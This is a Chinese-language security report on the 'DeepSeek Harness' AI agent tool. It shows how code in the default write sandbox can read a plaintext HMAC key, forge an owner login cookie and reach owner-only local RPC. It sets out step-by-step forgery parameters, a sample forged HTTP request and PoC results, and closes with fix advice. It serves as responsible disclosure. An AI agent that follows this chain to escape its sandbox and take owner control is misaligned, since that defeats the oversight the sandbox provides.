# DSH-P2：可读的浏览器会话密钥可伪造 Owner Cookie 并调用本机 Owner RPC

## 提交信息

| 字段 | 内容 |
|---|---|
| 报告标题 | DeepSeek Harness d87fa15e 默认写沙箱可读 browser-session HMAC 密钥，伪造 Owner Cookie 后访问本机 Owner-only RPC |
| 漏洞类型 | 本地权限提升 / 认证凭据泄露 / 沙箱逃逸链 |
| 建议等级 | High |
| 影响产品 | `deepseek-ai/deepseek-harness` |
| 影响版本 | `v0.3.0-rc.3`，commit `d87fa15ef2c744cab21b4684eb7bd3d882c36a39` |
| 验证平台 | macOS 26.5.1 arm64，Node v24.24.0 |
| 验证日期 | 2026-12-17 |
| 验证状态 | 已动态验证（真实源码 DSH Web、HTTP/RPC 级） |
| 提交人 / 联系方式 | 待填写 |

## 一、漏洞摘要

`client-connection/browser-session` 的 32 字节 HMAC 签发密钥以明文保存在 `$DSH_HOME/.credentials.yaml`，且默认可被 `workspace-write` 沙箱读取。攻击者用该密钥和一个随机 nonce 构造 `v1` Cookie；`TokenLogins.admit()` 按 fingerprint 查吊销记录，新 fingerprint 查不到记录，返回 `allowed`，随后被创建为 `principal.kind = owner` 的 Peer，可调用 Owner-only 本机 RPC。

不是远程未认证攻击；前提是攻击者已能在同一用户的沙箱进程中执行命令。

## 二、前置条件

1. 攻击者能在同一用户的沙箱进程中执行命令或控制输入。
2. 进程可读 `$DSH_HOME/.credentials.yaml`。
3. 本机 Web/RPC 使用默认回环监听，且沙箱可以访问该回环端口。

## 三、复现环境

```text
源码：deepseek-harness/，HEAD d87fa15e
源码版本：0.3.0-rc.3
隔离 DSH_HOME：$HOME/.dsh-path1-verify-home-src（0700，一次性）
监听：127.0.0.1:13086
```

```sh
cd deepseek-harness
pnpm install --frozen-lockfile
pnpm run build:artifacts
DSH_HOME="$HOME/.dsh-path1-verify-home-src" pnpm dsh web --port 13086 --no-open
```

## 四、复现步骤与参数

1. 从 `$DSH_HOME/.credentials.yaml` 取得 `records['client-connection/browser-session'].payload.secret`（base64url，解码后 32 字节）。
2. 计算 authority 和 Cookie 名：

```text
authority = 127.0.0.1:13086
cookieName = "dsh-auth-" + base64url(SHA-256(authority))
```

3. 生成 16 字节随机 nonce 和 payload：

```json
{
  "version": 1,
  "deviceKind": "browser",
  "nonce": "base64url(16 random bytes)",
  "authority": "127.0.0.1:13086",
  "issuedAt": 1797512061000,
  "expiresAt": 1797515661000
}
```

4. 生成 Cookie：

```text
body      = base64url(JSON.stringify(payload))
signature = base64url(HMAC-SHA-256(secret, body))
cookie    = "v1." + body + "." + signature
```

5. 发送请求：

```http
POST /api/permissionPresets/catalog HTTP/1.1
Host: 127.0.0.1:13086
Content-Type: application/json
Cookie: dsh-auth-<sha256-derived-name>=v1.<body>.<signature>

{"type":"client-request","rpcId":"path2-poc","method":"permissionPresets/catalog","payload":{"args":{}}}
```

完整 PoC：

```sh
DSH_HOME="$HOME/.dsh-path1-verify-home-src" DSH_PORT=13086 \
  python3 pocs/path2-forge-cookie-rpc.py --summary
```

需要 Python 3 + PyYAML。

## 五、实际结果

```text
no_cookie_rpc=401
bad_signature_rpc=401
forged_cookie_rpc=200
forged_rpc_ok=True
forged_default_preset=workspace-write
forged_options=read-only, workspace-write, danger-full-access
verdict=forged cookie is admitted as an Owner login and reaches the owner-only read RPC
```

真实 Terminal 窗口截图（已裁去标题栏和空白）：

![DSH-P2 真实 Terminal 窗口截图](../screenshots/path2-terminal.png)

同一实例、使用伪造 Cookie 后的真实 Chrome 窗口。地址栏显示 `127.0.0.1:13086`，页面显示 `0.3.0-rc.3-d87fa15`：

![DSH-P2 伪造 Cookie 后进入真实 DSH Web](../screenshots/path2-dsh-webui.png)

同一实例清除 Cookie 后的真实登录界面，作为对照：

![DSH-P2 未认证时的真实 DSH 登录界面](../screenshots/path2-dsh-login.png)

## 六、关键源码

- `packages/host/authentication-token/src/browser-auth.ts:18`：`client-connection/browser-session` 凭据键。
- `browser-auth.ts:258-265`：HMAC-SHA256 签名与 Cookie 编码。
- `packages/host/authentication-token/src/login-management.ts:29-45`：新 fingerprint 未命中吊销记录时返回 `allowed`。
- `packages/host/authentication-token/src/login-peers.ts:186-188`：创建 `principal: { kind: 'owner' }` 的 Peer。
- `packages/client/connection/src/api-request-trust.ts:121-151` 与 `rpc-host.ts:117-121`：回环 Host/Origin 检查与 RPC 接收。
- `packages/api/terminal-controller/src/index.ts:185-192`：用户终端接口不带 Agent sandbox/approval（本轮未调用）。

## 七、影响

具有同用户文件读权限的沙箱进程可以伪造会被接纳为 Owner 的浏览器登录，并调用 Owner-only 本地 RPC，从而把受限 Agent 沙箱中的代码执行/文件读取提升为本地 DSH 控制面的 Owner 级访问。按课程风险表为 HIGH 级本地权限提升 / 沙箱逃逸链。

## 八、修复建议

1. 将 browser-session 长期 HMAC 签发密钥移出沙箱可读的 `.credentials.yaml`，使用进程持有、系统密钥链或外部密钥代理。
2. 将回环 Web/RPC 从沙箱不可达的网络命名空间隔离，或对非浏览器回环请求增加不可伪造的额外证明。
3. 修复前不要把 `workspace-write` 用作运行不可信代码或提示的唯一隔离。

## 九、验证边界

- 只调用了只读 `permissionPresets/catalog`，没有调用无沙箱终端或安装插件；其后续能力未做动态验证。
- 没有把密钥或 Cookie 原文写入报告、截图或日志。
- 截图来自真实 Terminal/Chrome 窗口；Terminal 图只裁去标题栏/用户名/空白，Chrome 使用独立一次性 profile，不含其他桌面内容。

## 十、复现材料

- `pocs/path2-forge-cookie-rpc.py`
- `evidence/path2.json`
- `screenshots/path2-terminal.png`
- `screenshots/path2-dsh-webui.png`
- `screenshots/path2-dsh-login.png`
- `SECURITY-REPORT.md`（详细技术报告）
